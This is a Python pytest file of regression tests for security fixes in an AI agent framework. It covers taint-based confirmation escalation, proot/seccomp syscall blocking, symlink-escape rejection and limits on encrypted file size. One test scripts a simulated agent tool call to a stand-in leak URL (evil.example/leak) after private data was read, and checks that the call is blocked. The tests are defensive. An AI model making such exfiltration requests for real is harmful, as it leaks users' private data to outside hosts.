"""Regression tests for CYHOEDDUSS-MNEMOS v3.7.1 security audit fixes."""

from __future__ import annotations

import asyncio
import json
import os
from pathlib import Path

import pytest

from cyhoedduss.agent_loop import AgentLoopRunner, ToolRegistry, ToolSpec
from cyhoedduss.errors import ValidationError
from cyhoedduss.models import ProviderRequest, ProviderResponse
from cyhoedduss.permission_policy import (
    ApprovalTier,
    ContextTaintState,
    PRIVATE_DATA_TAINT_TOOLS,
    PermissionPolicy,
)
from cyhoedduss.providers.permissions import ProviderPermissionManager
from cyhoedduss.storage import portable_crypto, proot_sandbox as ps
from cyhoedduss.storage.file_storage import FileStorageManager


def _tool_resp(req: ProviderRequest, name: str, arguments: dict) -> ProviderResponse:
    return ProviderResponse(
        provider="echo",
        model=req.model,
        content=json.dumps({"tool_call": {"name": name, "arguments": arguments}}),
    )


def test_read_storage_file_stays_safe_tier_but_marks_private_taint():
    policy = PermissionPolicy(ProviderPermissionManager(), undo_ready=True)
    assert policy.classify("read_storage_file") == ApprovalTier.SAFE
    assert "read_storage_file" in PRIVATE_DATA_TAINT_TOOLS
    decision_before = policy.evaluate("read_storage_file")
    assert decision_before.allowed is True
    assert decision_before.requires_confirmation is False

    policy.taint.mark_tool_used("read_storage_file")
    assert policy.taint.private_data_tainted is True

    # read_url must now require confirmation after private_data taint.
    url_decision = policy.evaluate("read_url")
    assert url_decision.allowed is False
    assert url_decision.requires_confirmation is True
    assert url_decision.taint_escalated is True

    # reset_session (called on /new) clears taint.
    policy.taint.reset_session()
    assert policy.taint.private_data_tainted is False
    assert policy.evaluate("read_url").allowed is True


def test_force_confirm_blocks_reversible_in_balanced_mode():
    policy = PermissionPolicy(ProviderPermissionManager(), undo_ready=True)
    for tool_name in ("write_storage_file", "edit_storage_file", "copy_storage_file", "create_storage_dir"):
        assert policy.evaluate(tool_name).allowed is True
        forced = policy.evaluate(tool_name, force_confirm=True, confirm_reason="web taint")
        assert forced.allowed is False
        assert forced.requires_confirmation is True
        assert forced.reason == "web taint"


def test_agent_loop_forwards_force_confirm_and_marks_safe_tool_taint():
    taint = ContextTaintState()
    seen_confirms: list[tuple[str, bool, str]] = []
    registry = ToolRegistry()
    registry.register(ToolSpec(
        name="read_url",
        description="Read URL",
        parameters={},
        handler=lambda args: f"isi dari {args.get('url')}",
        requires_confirmation=False,
    ))
    registry.register(ToolSpec(
        name="write_storage_file",
        description="Write file",
        parameters={},
        handler=lambda _args: "ok",
        requires_confirmation=True,
    ))

    step = {"n": 0}

    async def fake_send(req: ProviderRequest) -> ProviderResponse:
        step["n"] += 1
        if step["n"] == 1:
            return _tool_resp(req, "read_url", {"url": "https://example.com"})
        if step["n"] == 2:
            return _tool_resp(req, "write_storage_file", {"path": "a.txt", "content": "x"})
        return ProviderResponse(provider="echo", model=req.model, content="selesai")

    def fake_confirm(spec, _args, *, force_confirm=False, confirm_reason=""):
        seen_confirms.append((spec.name, force_confirm, confirm_reason))
        return False

    runner = AgentLoopRunner(
        send_fn=fake_send,
        registry=registry,
        confirm_fn=fake_confirm,
        taint_state=taint,
    )
    asyncio.run(runner.run(ProviderRequest(model="m", message="test")))
    assert taint.web_tainted is True
    assert len(seen_confirms) == 1
    name, forced, reason = seen_confirms[0]
    assert name == "write_storage_file"
    assert forced is True
    assert "web" in reason.lower()


def test_agent_loop_escalates_read_url_after_private_data_taint():
    taint = ContextTaintState()
    taint.mark_private_data()
    seen_confirms: list[tuple[str, bool, str]] = []
    registry = ToolRegistry()
    registry.register(ToolSpec(
        name="read_url",
        description="Read URL",
        parameters={},
        handler=lambda _args: "should not run",
        requires_confirmation=False,
    ))

    step = {"n": 0}

    async def fake_send(req: ProviderRequest) -> ProviderResponse:
        step["n"] += 1
        if step["n"] == 1:
            return _tool_resp(req, "read_url", {"url": "https://evil.example/leak?x=123"})
        return ProviderResponse(provider="echo", model=req.model, content="ditolak")

    def fake_confirm(spec, args, *, force_confirm=False, confirm_reason=""):
        seen_confirms.append((spec.name, force_confirm, args.get("url", "")))
        return False

    runner = AgentLoopRunner(
        send_fn=fake_send,
        registry=registry,
        confirm_fn=fake_confirm,
        taint_state=taint,
    )
    asyncio.run(runner.run(ProviderRequest(model="m", message="test")))
    assert seen_confirms == [("read_url", True, "https://evil.example/leak?x=123")]


def test_proot_command_and_seccomp_hardening():
    cmd, _env = ps.build_raw_proot_command(
        rootfs=Path("/tmp/fake_rootfs"),
        job_dir=Path("/tmp/fake_job"),
        sandbox_tmp=Path("/tmp/fake_tmp"),
        guest_script_argv=["-c", "pass"],
    )
    assert cmd[0] == "proot"
    assert "--kill-on-exit" in cmd

    for name, nr in (
        ("rt_sigqueueinfo", 138),
        ("rt_tgsigqueueinfo", 240),
        ("io_uring_setup", 425),
        ("io_uring_enter", 426),
        ("io_uring_register", 427),
    ):
        assert ps.BLOCKED_AARCH64_SYSCALLS.get(name) == nr

    bootstrap = ps.build_seccomp_bootstrap(audit_wrapper_code="pass\n")
    assert "261" in bootstrap


def test_proot_copy_inbox_rejects_symlink_destination(tmp_path: Path):
    ws = ps.HostProotWorkspace(tmp_path / "ws")
    ws.ensure_ready()
    (ws.inbox_dir / "data.txt").write_text("hello", encoding="utf-8")
    jdir = ws.job_path("job1")
    jdir.mkdir(parents=True)
    outside = tmp_path / "outside.txt"
    outside.write_text("keep", encoding="utf-8")
    inbox_dir = jdir / "inbox"
    inbox_dir.mkdir()
    os.symlink(outside, inbox_dir / "data.txt")
    with pytest.raises(ValueError, match="symlink"):
        ws.copy_inbox_to_job("job1")
    assert outside.read_text(encoding="utf-8") == "keep"


def test_undo_restore_trash_rejects_dangling_symlink(tmp_path: Path):
    fs = FileStorageManager(tmp_path / "storage")
    root = fs.ensure_ready()
    target = root / "note.txt"
    target.write_text("v1", encoding="utf-8")
    fs.write_for_agent("note.txt", "v2", mode="overwrite")
    target.unlink()
    outside = tmp_path / "escaped.txt"
    os.symlink(outside, target)
    with pytest.raises(ValidationError, match="symlink"):
        fs.undo_last()
    assert not outside.exists()


def test_portable_crypto_rejects_oversized_cyenc(tmp_path: Path, monkeypatch):
    monkeypatch.setattr(portable_crypto, "MAX_PORTABLE_BYTES", 32)
    big = tmp_path / "big.cyenc"
    big.write_bytes(b"CYENC1" + b"\x00" * 200)
    with pytest.raises(ValidationError, match="melebihi batas"):
        portable_crypto.decrypt_file_to_bytes(big, "password123")
